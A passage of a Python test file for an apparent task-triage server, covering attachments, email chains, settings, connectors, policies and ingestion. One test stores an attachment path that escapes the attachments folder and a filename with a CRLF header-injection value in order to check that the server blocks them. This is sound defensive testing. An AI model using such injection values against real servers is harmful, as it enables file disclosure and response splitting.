        self.assertEqual(c.get(f'/api/tasks/{shut}').json()['task']['Status'], 'open')

    def test_attachments_are_kept_served_and_counted(self):
        """"See below" mail is a screenshot with a sentence on top - a text-only funnel threw the
        actual ask away. The bytes go to disk, the panel draws the images, the row shows a clip."""
        import base64
        from taskuary import channels
        mid = server.store.add_message({'ExternalId': 'graph:ATT1', 'Channel': 'email', 'Subject': 'Payroll File Imports',
                                        'FromEmail': 'dreyes@northwind.example', 'SentAt': '2026-08-19 15:03',
                                        'BodyText': 'We need to fix this error. See below.', 'Status': 'filed'})
        png = base64.b64encode(bytes.fromhex('89504e470d0a1a0a')).decode()
        channels.save_attachments(server.store, mid, [
            {'id': 'a1', 'name': 'payroll.png', 'contentType': 'image/png', 'size': 8, 'isInline': True, 'contentBytes': png},
            {'id': 'a2', 'name': 'ledger.xlsx', 'size': 4096,
             'contentType': 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet', 'contentBytes': png},
            {'id': 'a3', 'name': 'forwarded mail', 'size': 900},          # itemAttachment: no bytes to keep
        ], 'graph:ATT1')
        rows = c.get(f'/api/messages/{mid}/attachments').json()['data']
        self.assertEqual([r['name'] for r in rows], ['payroll.png', 'ledger.xlsx', 'forwarded mail'])
        self.assertEqual([r['is_image'] for r in rows], [True, False, False])
        self.assertIsNone(rows[2]['url'])                                  # nothing saved, so nothing to serve
        img = c.get(rows[0]['url'])
        self.assertEqual((img.status_code, img.headers['content-type']), (200, 'image/png'))
        self.assertIn('inline', img.headers.get('content-disposition', ''))
        self.assertIn('attachment', c.get(rows[1]['url']).headers.get('content-disposition', ''))
        self.assertEqual(c.get(f'/api/attachments/{rows[2]["id"]}').status_code, 404)
        # re-running the same Graph payload never duplicates them, and the feed row carries the count
        self.assertEqual(channels.save_attachments(server.store, mid, [{'id': 'a1', 'name': 'payroll.png'}], 'graph:ATT1'), 0)
        row = next(r for r in c.get('/api/feed').json()['data'] if r['MessageId'] == mid)
        self.assertEqual(row['Attachments'], 3)
        self.assertEqual(c.post(f'/api/messages/{mid}/attachments/fetch', json={}).status_code, 422)  # no Outlook connection
        self.assertEqual(c.get('/api/messages/999999/attachments').status_code, 404)

    def test_the_whole_email_carries_the_mails_it_forwards_and_a_watch_its_back_line(self):
        # a note forwarding a chain: the open message hands the screen the chain as its mails (2026-11-30: it was nowhere on the task)
        tid = server.store.create_task({'Title': 'SFTP host change', 'Kind': 'task', 'Status': 'open'}, 'test')
        mid = server.store.add_message({'ExternalId': 'graph:CHAIN1', 'Channel': 'email', 'Subject': 'FW: SFTP host change', 'TaskId': tid,
                                        'FromEmail': 'paula@northwind.example', 'SentAt': '2026-11-30 09:00', 'Status': 'routed',
                                        'BodyText': 'Adding Alex to this.\n\nFrom: Ray Colton <ray@vendor.example>\nSent: Friday, November 27, '
                                                    '2026 4:12 PM\nSubject: SFTP host change\n\nThe new host is live on our side.'})
        got = c.get(f'/api/messages/{mid}').json()
        self.assertEqual([(x['from'], x['text']) for x in got['Chain']], [('Ray Colton', 'The new host is live on our side.')])
        self.assertEqual(c.get(f'/api/tasks/{tid}').json()['watchBack'], '')
        server.store.update_task(tid, {'WatchedAt': '2026-11-30 09:05:00'}, 'test')
        self.assertTrue(c.get(f'/api/tasks/{tid}').json()['watchBack'].startswith('back when the thread moves'))

    def test_a_reply_on_an_outlook_chain_opens_as_its_note_over_each_earlier_mail(self):
        # the owner, 2026-12-02: a reply with a signature on a two-mail Outlook chain read as one long email; each From:/Sent:/To:/Subject:
        # block is a mail of its own, with its own header, and the note is the reply's words alone
        mid = server.store.add_message({'ExternalId': 'graph:CHAIN2', 'Channel': 'email', 'Subject': 'RE: Q4 planning review',
                                        'FromEmail': 'erin@northwind.example', 'SentAt': '2026-12-02 07:32', 'Status': 'filed',
                                        'BodyText': 'Thursday works for me. I will send the agenda tonight.\n\nErin Blake\nOperations Lead | Northwind\n'
                                                    '555-010-4400\n\nFrom: Gail Moreno <gail@northwind.example>\nSent: Thursday, November 19, 2026 3:30 PM\n'
                                                    'To: Erin Blake <erin@northwind.example>\nSubject: RE: Q4 planning review\n\nCould we move the review '
                                                    'to Thursday afternoon instead?\n\nGail\n\nFrom: Erin Blake <erin@northwind.example>\nSent: Wednesday, '
                                                    'November 18, 2026 9:12 AM\nTo: Gail Moreno <gail@northwind.example>\nSubject: Q4 planning review\n\n'
                                                    'Here is the draft schedule for the quarter. Comments welcome.'})
        got = c.get(f'/api/messages/{mid}').json()
        self.assertEqual([(x['from'], x['email'], x['sent'], x['subject']) for x in got['Chain']],
                         [('Gail Moreno', 'gail@northwind.example', 'Thursday, November 19, 2026 3:30 PM', 'RE: Q4 planning review'),
                          ('Erin Blake', 'erin@northwind.example', 'Wednesday, November 18, 2026 9:12 AM', 'Q4 planning review')])
        self.assertTrue(got['Chain'][0]['text'].startswith('Could we move the review'))
        self.assertEqual(got['Chain'][1]['text'], 'Here is the draft schedule for the quarter. Comments welcome.')
        self.assertTrue(got['ReadText'].startswith('Thursday works for me.'))
        self.assertNotIn('Sent:', got['ReadText'])

    def test_a_chat_photo_is_not_mail_so_it_is_never_a_signature_logo(self):
        """A WhatsApp photo is saved inline and small - the shape of a signature's logo in mail - and stood as a chip in the open
        message. Each row says whether it rode in on mail, so the panel keeps the logo rule to mail alone."""
        import base64
        from taskuary import channels
        jpg = base64.b64encode(bytes.fromhex('ffd8ffe000104a464946')).decode()
        for ch, ext, mail in (('whatsapp', 'whatsapp:111@s.whatsapp.net:P1', False), ('email', 'graph:LOGO1', True)):
            mid = server.store.add_message({'ExternalId': ext, 'Channel': ch, 'FromName': 'Erin Blake', 'SentAt': '2026-10-29 09:00',
                                            'BodyText': '(no text - see the attachment)', 'Status': 'filed'})
            channels.save_attachments(server.store, mid, [{'id': 'p', 'name': '3EB07A1B2C3D4E5F.jpg', 'contentType': 'image/jpeg',
                                                           'size': 14 * 1024, 'isInline': True, 'contentBytes': jpg}], ext)
            row, = c.get(f'/api/messages/{mid}/attachments').json()['data']
            self.assertEqual((row['inline'], row['is_image'], row['mail']), (True, True, mail), ch)

    def test_attachment_url_stays_in_the_attachments_dir_and_does_not_script(self):
        """A Path pointing at config.toml used to be served as the attachment. SVG marked
        image/svg+xml used to render as a document on this origin when opened in a tab,
        and a CR/LF in the filename used to split Content-Disposition."""
        from taskuary import artifacts
        mid = server.store.add_message({'ExternalId': 'graph:ATTESC', 'Channel': 'email',
                                        'Subject': 'escaped', 'Status': 'filed'})
        outside = config.home() / 'not-an-attachment.txt'
        outside.write_text('secret', encoding='utf-8')
        aid_out = server.store.add_attachment({'MessageId': mid, 'ExternalId': 'esc:out',
                                               'Name': 'secrets.txt', 'ContentType': 'text/plain',
                                               'Path': str(outside)})
        self.assertEqual(c.get(f'/api/attachments/{aid_out}').status_code, 404)
        svg = artifacts.attachment_dir(mid) / '0-chart.svg'
        svg.write_text('<svg xmlns="http://www.w3.org/2000/svg"></svg>', encoding='utf-8')
        aid_svg = server.store.add_attachment({'MessageId': mid, 'ExternalId': 'esc:svg',
                                              'Name': 'chart.svg\r\nX-Injected: yes',
                                              'ContentType': 'image/svg+xml', 'Path': str(svg)})
        r = c.get(f'/api/attachments/{aid_svg}')
        self.assertEqual(r.status_code, 200)
        disp = r.headers.get('content-disposition', '')
        self.assertIn('attachment', disp)
        self.assertNotIn('\r', disp)
        self.assertNotIn('X-Injected', disp)
        self.assertEqual(r.headers.get('x-content-type-options'), 'nosniff')
        self.assertEqual(r.headers.get('content-type', '').split(';')[0].strip(), 'image/svg+xml')

    def test_settings_roundtrip(self):
        self.assertEqual(c.patch('/api/settings', json={'name': 'feed_days', 'value': '7'}).json(), {'ok': True})
        vals = {s['Name']: s['Value'] for s in c.get('/api/settings').json()['data']}
        self.assertEqual(vals['feed_days'], '7')

    def test_settings_patch_holds_each_knob_to_its_type_and_range(self):
        from contextlib import closing
        from taskuary import ingest
        from taskuary.store import DEFAULT_SETTINGS, MemoryStore
        with closing(MemoryStore()) as s, mock.patch.object(server, 'store', s):
            before = s.get_settings()
            for name, value in (('sign_replies', 'maybe'), ('sign_replies', ' '), ('git_flow', 'yolo'), ('git_flow', ''),
                                ('suggest_by', 'connector:999'), ('auto_sessions', '40'), ('auto_sessions', '0'),
                                ('auto_sessions', '6.5'), ('auto_sessions', 'sNaN'), ('auto_sessions', '6.00000000000000001'),
                                ('auto_sessions_light', '2.5'), ('fyi_batch', '11'), ('fyi_batch', '4.2'),
                                ('kb_semantic_min', '1.5'), ('feed_days', '-5'), ('auto_sessions', None),
                                ('sign_replies', None), ('git_flow', None)):
                r = c.patch('/api/settings', json={'name': name, 'value': value})
                self.assertEqual(r.status_code, 422, f'{name}={value!r}: {r.text}')
            self.assertEqual(s.get_settings(), before)
            for name, value, stored in (('sign_replies', ' 1 ', '1'), ('git_flow', 'pr', 'pr'),
                                        ('suggest_by', 'off', 'off'), ('auto_sessions', ' 6.0 ', '6'),
                                        ('kb_semantic_min', '0.5', '0.5'), ('feed_days', '', DEFAULT_SETTINGS['feed_days'])):
                r = c.patch('/api/settings', json={'name': name, 'value': value})
                self.assertEqual(r.status_code, 200, r.text)
                self.assertEqual(s.get_setting(name), stored)
            self.assertEqual(ingest.auto_sessions(s), 6)
            self.assertEqual(next(row['Value'] for row in s.list_settings() if row['Name'] == 'feed_days'), '')

    def test_settings_patch_uses_the_installations_phone_walk_options(self):
        from contextlib import closing
        from taskuary import remote_assistant
        from taskuary.store import MemoryStore
        name = remote_assistant.WALK_KEY
        with closing(MemoryStore()) as s, mock.patch.object(server, 'store', s), \
                mock.patch.object(remote_assistant, 'doorway_state', return_value=[]) as doorways:
            s.set_setting(name, 'both', server.ACTOR)

            def options():
                rows = c.get('/api/settings').json()['data']
                return next(row['Options'] for row in rows if row['Name'] == name)

            payload = {'name': name, 'value': 'slack_bot'}
            self.assertNotIn('slack_bot', options())
            self.assertEqual(c.patch('/api/settings', json=payload).status_code, 422)
            self.assertEqual(s.get_setting(name), 'both')
            doorways.return_value = [{'channel': 'slack_bot'}]
            self.assertIn('slack_bot', options())
            self.assertEqual(c.patch('/api/settings', json=payload).status_code, 200)
            self.assertEqual(s.get_setting(name), 'slack_bot')
            doorways.return_value = []
            self.assertIn('slack_bot', options())
            self.assertEqual(c.patch('/api/settings', json=payload).status_code, 200)

    def test_only_installed_brains_are_offered_and_a_missing_one_still_says_so(self):
        """A CLI that is not on this machine cannot run anything, so it is not a choice.

        brain_list was every key in cli_connections, so a CLI the owner never installed - or removed -
        stayed on every dispatch menu app-wide and failed only when it was started (2026-09-18). Its
        MODELS stay served either way: a task still pinned to it has to be able to name it.
        """
        self.assertEqual(c.put('/api/cli/connections/ghost-cli', json={
            'cmd': 'ghost-cli-not-on-this-machine', 'args': ['-p'], 'timeout': 900}).status_code, 200)
        try:
            body = c.get('/api/agents').json()
            self.assertNotIn('ghost-cli', body['brain_list'])
            self.assertIs(body['brain_models']['ghost-cli']['installed'], False)
            self.assertIn('models', body['brain_models']['ghost-cli'])
            for name in body['brain_list']:
                self.assertIs(body['brain_models'][name]['installed'], True)
        finally:
            self.assertEqual(c.delete('/api/cli/connections/ghost-cli').status_code, 200)

    def test_a_model_menu_carries_the_clis_own_labels_and_never_a_hand_typed_list(self):
        """The ids and the friendly names come from the CLI itself - claude's catalog, codex's cache."""
        body = c.get('/api/agents').json()
        for name, info in body['brain_models'].items():
            for m in info['models']:
                self.assertTrue(m['id'] and m['label'], f'{name} model row has no id/label: {m}')
            self.assertEqual(info['choices'], [m['id'] for m in info['models']] or info['choices'])
        # and the non-coding hand-off gets ONE entry per CLI, not one per worker profile
        picks = [b['pick'] for b in body['general_brains']]
        self.assertEqual(len(picks), len(set(picks)))

    def test_a_config_save_does_not_persist_env_server(self):
        """The Docker overlay lives on the shared cfg object a route save()s (a CLI connection here) — disk [server] must survive."""
        try: import tomllib
        except ImportError: import tomli as tomllib
        path = config.home() / 'config.toml'
        previous = path.read_text(encoding='utf-8') if path.exists() else None
        stored = {'host': '127.0.0.1', 'port': 7787, 'allowed_hosts': 'testserver'}     # ...an older build's token is taken off (config._owner_token)
        # allowed_hosts rides along: rewriting [server] wholesale used to drop the name the test
        # client calls this server by, and every later test in the process was refused at the Host
        path.write_text('[server]\nhost = "127.0.0.1"\nport = 7787\ntoken = "stored-secret"\nallowed_hosts = "testserver"\n', encoding='utf-8')
        old_server = dict(server.cfg.get('server') or {})
        try:
            with mock.patch.dict('os.environ', {'TASKUARY_HOST': '0.0.0.0', 'TASKUARY_TOKEN': 'from-env'}):
                server.cfg['server'] = dict(config.load()['server'])
                self.assertEqual(c.put('/api/cli/connections/overlay-cli', json={'cmd': 'overlay-echo-cli', 'timeout': 5},
                                       headers={'X-Taskuary-Token': 'from-env'}).status_code, 200)
                self.assertEqual((server.cfg['server']['host'], server.cfg['server']['token']),
                                 ('0.0.0.0', 'from-env'))
            disk = tomllib.loads(path.read_text(encoding='utf-8'))
            self.assertTrue(disk['server'].pop('agent_token', None))     # minted on load, belongs on disk
            self.assertEqual(disk['server'], stored)
            self.assertEqual(disk['cli_connections']['overlay-cli']['cmd'], 'overlay-echo-cli')
        finally:
            server.cfg['server'] = old_server
            (server.cfg.get('cli_connections') or {}).pop('overlay-cli', None)
            if previous is None: path.unlink(missing_ok=True)
            else: path.write_text(previous, encoding='utf-8')

    def test_sources_crud_run_and_delete(self):
        from taskuary import scopes                       # ...a stand-in that reads, declared so (an undeclared one waits as a write)
        p = mock.patch.dict(scopes.ACTIONS, {'_t': 'read'}); p.start(); self.addCleanup(p.stop)
        REGISTRY['_t'] = lambda cfg: ('2 rows', 'x\ny')
        try:
            cfg = {'type': '_t', 'title': 'T', 'every_minutes': 30}
            sid = c.post('/api/sources', json={'Channel': 'report', 'Address': 'T',
                                               'ConfigJson': json.dumps(cfg), 'Active': True}).json()['sourceId']
            from taskuary import reports
            out = reports.run_one(server.store, server.store.get_source(sid), None, 'manual')
            self.assertIn('2 rows', out['subject'])
            self.assertTrue(c.delete(f'/api/sources/{sid}').json()['ok'])
            self.assertEqual(c.delete(f'/api/sources/{sid}').status_code, 404)
        finally:
            REGISTRY.pop('_t')

    def test_tool_run_obeys_the_connections_authority(self):
        """Authority is the second gate, under the tool role: winrm runs PowerShell on a box,
        so it needs admin. Drop the card to read and the same call is refused - with a message
        that names the level it wanted - then raising it back lets the call through."""
        cid = next(x['ConnectorId'] for x in c.get('/api/connectors').json()['data'] if x['Type'] == 'winrm')
        c.post('/api/connectors', json={'ConnectorId': cid, 'Roles': 'report,tool', 'Active': True})
        REGISTRY['winrm'], real = lambda cfg: ('ran', 'output'), REGISTRY['winrm']
        try:
            self.assertTrue(c.post('/api/tools/run', json={'type': 'winrm', 'script': 'hostname'}).json()['ok'])
            c.post('/api/connectors', json={'ConnectorId': cid, 'Scope': 'read'})
            r = c.post('/api/tools/run', json={'type': 'winrm', 'script': 'hostname'})
            self.assertEqual(r.status_code, 403)
            self.assertIn('admin', r.json()['detail'])
            self.assertEqual(c.post('/api/connectors', json={'ConnectorId': cid, 'Scope': 'nonsense'}).status_code, 422)
            c.post('/api/connectors', json={'ConnectorId': cid, 'Scope': 'admin'})
            self.assertTrue(c.post('/api/tools/run', json={'type': 'winrm', 'script': 'hostname'}).json()['ok'])
        finally:
            REGISTRY['winrm'] = real
            c.post('/api/connectors', json={'ConnectorId': cid, 'Roles': 'report,tool', 'Active': False, 'Scope': 'admin'})

    def test_scope_catalog_lists_levels_and_defaults(self):
        j = c.get('/api/scopes').json()
        self.assertEqual([d['value'] for d in j['data']], ['read', 'write', 'admin'])
        self.assertIn('winrm', j['data'][2]['gains'])          # remote code shows up under admin
        self.assertNotIn('defaults', j)        # every connection starts at full (scopes.default_scope): no table of exceptions is served

    def test_tool_run_needs_the_tool_role(self):
        """An agent using a connected system: allowed for tool-role connections that are ON,
        refused otherwise, and errors come back as data instead of a 500. Catalog cards are
        seeded with the tool role from first launch - Active is what 'I set this up' means."""
        REGISTRY['_tool'] = lambda cfg: (f"ran {cfg.get('q')}", 'rows here')
        try:
            # no card at all is nothing the owner ever switched on: it does not run (audit 2026-09-02)
            r = c.post('/api/tools/run', json={'type': '_tool', 'q': 'select 1'})
            self.assertEqual(r.status_code, 403); self.assertIn('no connection card', r.json()['detail'])
            self.assertEqual(c.post('/api/tools/run', json={'type': 'nope'}).status_code, 422)
            cid = next(x['ConnectorId'] for x in c.get('/api/connectors').json()['data'] if x['Type'] == 'winrm')
            # seeded: tool role, Active=0. Used to run anyway.
            self.assertEqual(c.post('/api/tools/run', json={'type': 'winrm', 'script': 'hostname'}).status_code, 403)
            c.post('/api/connectors', json={'ConnectorId': cid, 'Roles': 'report', 'Active': True})
            self.assertEqual(c.post('/api/tools/run', json={'type': 'winrm', 'script': 'hostname'}).status_code, 403)
            c.post('/api/connectors', json={'ConnectorId': cid, 'Roles': 'report,tool', 'Active': True})
            REGISTRY['winrm'], real = lambda cfg: (_ for _ in ()).throw(RuntimeError('box unreachable')), REGISTRY['winrm']
            try:
                out = c.post('/api/tools/run', json={'type': 'winrm', 'script': 'hostname'}).json()
                self.assertEqual((out['ok'], 'box unreachable' in out['error']), (False, True))
            finally:
                REGISTRY['winrm'] = real
        finally:
            REGISTRY.pop('_tool')

    def test_preview_ok_and_error(self):
        REGISTRY['_p'] = lambda cfg: ('head', 'sum')
        try:
            r = c.post('/api/reports/preview', json={'type': '_p'}).json()
            self.assertEqual((r['ok'], r['headline'], r['summary']), (True, 'head', 'sum'))
        finally:
            REGISTRY.pop('_p')
        r = c.post('/api/reports/preview', json={'type': 'stooq'}).json()
        self.assertFalse(r['ok']); self.assertIn('roadmap', r['error'])

    def test_report_types(self):
        d = {x['type']: x['status'] for x in c.get('/api/report-types').json()['data']}
        self.assertEqual(d['mssql'], 'builtin'); self.assertEqual(d['mcp'], 'builtin')
        # postgres/mysql/snowflake left the roadmap: 'database' covers any connection string,
        # and the aws/azure cards cover s3_object and friends
        for t in ('database', 'aws', 's3_object', 'cloudwatch_logs', 'azure', 'azure_blob', 'azure_logs',
                  'prometheus', 'datadog'):
            self.assertEqual(d[t], 'builtin')
        self.assertEqual(d['graphql'], 'builtin')
        self.assertEqual((d['stooq'], d['netsuite_read']), ('planned', 'builtin'))      # NetSuite left the roadmap 2026-11-08 (apireads.json)

    def test_channel_connectors_seeded_and_secret_writeonly(self):
        rows = {x['Type']: x for x in c.get('/api/connectors').json()['data']}
        self.assertEqual(set(rows) >= {'outlook', 'teams', 'github'}, True)
        self.assertNotIn('Secret', rows['github'])
        cid = rows['outlook']['ConnectorId']
        c.post('/api/connectors', json={'ConnectorId': cid, 'ConfigJson': '{"tenant_id": "t1"}', 'Active': True})
        row = next(x for x in c.get('/api/connectors').json()['data'] if x['ConnectorId'] == cid)
        self.assertEqual((row['Active'], row['ConfigJson']), (1, '{"tenant_id": "t1"}'))
        self.assertEqual(row['HasSecret'], 0)
        c.post('/api/connectors', json={'ConnectorId': cid, 'Secret': 's3cret'})
        row = next(x for x in c.get('/api/connectors').json()['data'] if x['ConnectorId'] == cid)
        self.assertEqual(row['HasSecret'], 1); self.assertNotIn('s3cret', json.dumps(row))
        c.post('/api/connectors', json={'ConnectorId': cid, 'Active': False})

    def test_connector_roles_and_brain_choices(self):
        rows = {x['Type']: x for x in c.get('/api/connectors').json()['data']}
        self.assertEqual(rows['github']['Roles'], 'tool')            # github is a tool, not a trigger, by default
        self.assertEqual(rows['outlook']['Roles'], 'trigger,tool')
        cid = rows['github']['ConnectorId']
        try:
            self.assertTrue(c.post('/api/connectors', json={'ConnectorId': cid, 'Roles': 'trigger,tool'}).json()['ok'])
            row = next(x for x in c.get('/api/connectors').json()['data'] if x['ConnectorId'] == cid)
            self.assertEqual(row['Roles'], 'trigger,tool')
            self.assertEqual(c.post('/api/connectors', json={'ConnectorId': cid, 'Roles': 'trigger,wat'}).status_code, 422)
        finally:
            c.post('/api/connectors', json={'ConnectorId': cid, 'Roles': 'tool'})
        with mock.patch.object(server.hub_agents, 'connection_brains', lambda store, cfg=None: [('claude', {'cmd': 'claude'})]):
            b = c.get('/api/brains').json()
        self.assertNotIn('', [x['value'] for x in b['data']])          # no "auto - first connector" (2026-09-24)
        anthropic_value = f"connector:{rows['anthropic']['ConnectorId']}"
        self.assertIn('cli:claude', [x['value'] for x in b['data']])  # your connected CLI tool can be the brain
        # no key saved = not a choice: fifteen greyed rows buried the CLIs under the fold (2026-09-24)
        self.assertNotIn(anthropic_value, [x['value'] for x in b['data']])

    def test_connector_api_accepts_named_instances_of_one_type(self):
        made = []
        try:
            for name in ('Test IMAP east', 'Test IMAP west'):
                r = c.post('/api/connectors', json={'Type': 'imap', 'Name': name})
                self.assertEqual(r.status_code, 200, r.text)
                made.append(r.json()['connectorId'])
            rows = [x for x in c.get('/api/connectors').json()['data'] if x['ConnectorId'] in made]
            self.assertEqual([(x['Name'], x['Roles']) for x in rows],
                             [('Test IMAP east', 'trigger,tool'), ('Test IMAP west', 'trigger,tool')])
            self.assertEqual(c.post('/api/connectors', json={'Type': 'imap', 'Name': 'test imap east'}).status_code, 409)
        finally:
            for cid in made:
                server.store._exec('DELETE FROM connector WHERE ConnectorId=?', (cid,))

    def test_connector_test_fails_cleanly_without_creds(self):
        cid = next(x['ConnectorId'] for x in c.get('/api/connectors').json()['data'] if x['Type'] == 'teams')
        r = c.post(f'/api/connectors/{cid}/test').json()
        self.assertFalse(r['ok']); self.assertIn('tenant_id', r['detail'])
        # ...and the failure is left on the connector, with the place that fixes it, for the Advisor and the chat (2026-10-18)
        from taskuary import failures
        f = failures.standing(server.store, 'connector', cid)
        self.assertIn('tenant_id', f['why']); self.assertTrue(f['fix']['href'])
        self.assertEqual(c.post('/api/connectors/999999/test').status_code, 404)

    def test_github_discovery_on_pat_save(self):
        from unittest import mock
        cid = next(x['ConnectorId'] for x in c.get('/api/connectors').json()['data'] if x['Type'] == 'github')
        with mock.patch('taskuary.channels.github_discover', return_value={'login': 'u', 'repos': 2, 'added': 2}):
            r = c.post('/api/connectors', json={'ConnectorId': cid, 'Secret': 'ghp_x'}).json()
        self.assertEqual(r['discovery'], {'login': 'u', 'repos': 2, 'added': 2,
                                          'said': 'authenticated as u · 2 repos discovered · 2 sources added · repo map written to SOUL.md'})

    def test_mssql_endpoints(self):
        with mock.patch('taskuary.mssql.drivers', return_value=['ODBC Driver 18 for SQL Server']):
            self.assertEqual(c.get('/api/mssql/drivers').json()['data'], ['ODBC Driver 18 for SQL Server'])
        with mock.patch('taskuary.mssql.test', return_value={'ok': True, 'version': 'v', 'database': 'd'}):
            self.assertTrue(c.post('/api/mssql/test', json={'server': 'localhost'}).json()['ok'])

    def test_policies_crud(self):
        r = c.post('/api/policies', json={'Name': 'quiet fyi', 'Kind': 'keyword', 'Pattern': 'newsletter',
                                          'Action': 'ignore', 'Reason': 'noise', 'SortOrder': 10}).json()
        self.assertTrue(r['ok'])
        rows = c.get('/api/policies').json()['data']
        me = next(p for p in rows if p['PolicyId'] == r['policyId'])
        self.assertEqual((me['Action'], me['Active']), ('ignore', 1))
        c.post('/api/policies', json={'PolicyId': r['policyId'], 'Active': False})
        me = next(p for p in c.get('/api/policies').json()['data'] if p['PolicyId'] == r['policyId'])
        self.assertEqual(me['Active'], 0)
        self.assertEqual(c.post('/api/policies', json={'Name': 'incomplete'}).status_code, 422)

    def test_policy_refuses_an_action_the_engine_never_honours(self):
        """The page once defaulted a new rule to 'draft', which matches nothing - the rule looked set and never fired."""
        bad = c.post('/api/policies', json={'Name': 'x', 'Kind': 'keyword', 'Pattern': 'y', 'Action': 'draft', 'Reason': 'z'})
        self.assertEqual(bad.status_code, 422)
        self.assertIn('skip, ignore or escalate', bad.json()['detail'])
        self.assertEqual(c.post('/api/policies', json={'Name': 'x', 'Kind': 'subject', 'Action': 'ignore', 'Reason': 'z'}).status_code, 422)
        self.assertFalse(any(p['Name'] == 'x' for p in c.get('/api/policies').json()['data']))

    def test_skip_policy_applies_to_history_through_the_api(self):
        for i in range(2):
            c.post('/api/ingest/push', json={'wait': True, 'external_id': f'flood{i}', 'subject': 'Provisioning notice',
                                             'body': 'automated, no action required', 'from_email': 'flood@vendor.com',
                                             'channel': 'email'})
        seen = lambda: [m for m in c.get('/api/feed').json()['data'] if m['FromEmail'] == 'flood@vendor.com']
        self.assertEqual(len(seen()), 2)
        r = c.post('/api/policies', json={'Name': 'skip:flood@vendor.com', 'Kind': 'sender', 'Pattern': 'flood@vendor.com',
                                          'Action': 'skip', 'Reason': 'flood sender', 'SortOrder': 10, 'Active': True}).json()
        self.assertEqual(r['affected'], 2)                       # the back catalogue leaves the timeline too
        self.assertEqual(seen(), [])
        back = c.post('/api/policies', json={'PolicyId': r['policyId'], 'Active': False}).json()
        self.assertEqual((back['affected'], len(seen())), (2, 2))   # switching it off restores them

    def test_a_pushed_arrival_carries_its_files_to_triage_and_onto_its_row(self):
        """A chat line that is only a picture, pushed in: the push road took no files, so it landed as "see the attachment" with none
        there, triage read nothing to do and it was put on no task. One road now (channels.arrive): triage sees it, the row keeps it."""
        png = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='
        seen = []
        def brain(s_, u_, images=None, **kw):
            seen.append(images)
            return json.dumps({'intent': 'task' if images else 'fyi', 'why': 'the picture shows the export failing' if images else 'no words, no file'})
        with mock.patch('taskuary.server._llm', return_value=brain):
            out = c.post('/api/ingest/push', json={'wait': True, 'external_id': 'pic-only-1', 'channel': 'whatsapp', 'subject': '', 'body': '(no text - see the attachment)',
                                                   'from_name': 'Gail Moreno', 'from_email': 'whatsapp:15550100', 'conversation_id': 'whatsapp:room-pic',
                                                   'attachments': [{'name': 'export.png', 'contentType': 'image/png', 'contentBytes': png, 'isInline': True}]}).json()
        self.assertTrue(any(i and i[0][0] == 'image/png' for i in seen), seen)            # triage was handed the picture
        self.assertTrue(out['task_id'], out)                                              # ...so the arrival is on a task
        atts = server.store.list_attachments(out['message_id'])
        self.assertEqual([(a['Name'], a['ContentType'], bool(a['Path'])) for a in atts], [('export.png', 'image/png', True)])

    def test_a_pushed_line_that_names_a_file_it_did_not_bring_never_says_see_the_attachment(self):
        """A chat line that was only a picture, pushed in without it: it landed as "see the attachment" with none on its row, and its agent
        searched the thread, the task and the chat app for a file Taskuary never had. Said as the pollers say a file they could not read."""
        brain = lambda *a, **kw: json.dumps({'intent': 'fyi', 'why': 'nothing to do'})
        with mock.patch('taskuary.server._llm', return_value=brain):
            out = c.post('/api/ingest/push', json={'wait': True, 'external_id': 'pic-gone-1', 'channel': 'whatsapp', 'subject': '', 'body': '(no text - see the attachment)',
                                                   'from_name': 'Gail Moreno', 'from_email': 'whatsapp:15550100', 'conversation_id': 'whatsapp:room-gone'}).json()
        row = server.store.get_message(out['message_id'])
        self.assertEqual(server.store.list_attachments(out['message_id']), [])
        self.assertEqual(row['BodyText'], '[A file in this message could not be read - open the chat in WhatsApp to see it.]')

    def test_the_notes_page_api_is_gone(self):
        """The notes were a second memory read only on a matching word (the owner, 2026-10-27: "probably garbage, remove it"):
        every row is a LEARNED.md line now, and nothing lists, adds or switches notes any more."""
        self.assertIn(c.post('/api/memory', json={'note': 'x', 'scope': 'global'}).status_code, (404, 405))
        self.assertIn(c.patch('/api/memory/1', json={'active': False}).status_code, (404, 405))

    def test_not_a_task_learns_and_deletes(self):
        """It writes the verdict to MEMORY and nothing else. It used to also save a sender
        ignore POLICY, muting that address for good - a second, wider verdict hidden inside a
        button that says "not a task" (owner, 2026-08-30). Silencing a sender is its own
        button, "Skip this sender", where it is undoable and says what it does."""
        with mock.patch('taskuary.server._llm', return_value=lambda s_, u_: '{"intent": "task", "why": "x"}'):
            out = c.post('/api/ingest/push', json={'wait': True, 'subject': 'please fix the export', 'body': 'please fix the export job',
                                                   'from_email': 'noise@vendor.com', 'channel': 'api'}).json()
        tid = out['task_id']
        before = len(c.get('/api/policies').json()['data'])
        with teaching('Export job noise from vendor.com is never a task for you'):
            r = c.post(f'/api/tasks/{tid}/not-a-task').json()
        self.assertEqual(c.get(f'/api/tasks/{tid}').status_code, 404)
        # ...and what the verdict teaches is kept as a lesson; one press is one episode (the owner, 2026-11-24), not yet a line in use
        from taskuary import memory
        self.assertTrue(r['learned']['source'].startswith('msg'))
        self.assertIn('Export job noise from vendor.com is never a task for you', [l['text'] for l in memory.lessons(server.store)])
        self.assertNotIn('Export job noise from vendor.com is never a task for you', server.store.get_doc('learned'))
        self.assertNotIn('policy', r['learned'])
        self.assertEqual(len(c.get('/api/policies').json()['data']), before)      # nobody was muted
        self.assertFalse(any(p['Pattern'] == 'noise@vendor.com' for p in c.get('/api/policies').json()['data']))

    def test_a_pushed_arrival_lands_before_triage_reads_it_and_never_holds_the_next(self):
        """Twenty arrivals pushed back to back each held their request on the triage call (4-9 s apiece, two and a half minutes to
        land). The mail poll's road now: stored and on the timeline at once, judged by the store's drain beside the others."""
        import threading
        hold, asked = threading.Event(), []
        def brain(s_, u_, **kw):
            asked.append(u_); hold.wait(10)
            return json.dumps({'intent': 'task', 'why': 'asks for the rota'})
        self.addCleanup(hold.set)
        with mock.patch('taskuary.server._llm', return_value=brain):
            outs = [c.post('/api/ingest/push', json={'external_id': f'landfirst{i}', 'subject': f'the rota, part {i}', 'body': 'can you send the rota?',
                                                     'from_email': f'erin{i}@northwind.example', 'channel': 'email'}).json() for i in (1, 2)]
            rows = [server.store.get_message(o['message_id']) for o in outs]
            self.assertEqual([(o['status'], o['task_id'], r['Status']) for o, r in zip(outs, rows)], [('queued', None, 'triaging')] * 2)   # both landed, the model still held
            hold.set(); self.assertTrue(server.join_drains(timeout=10))
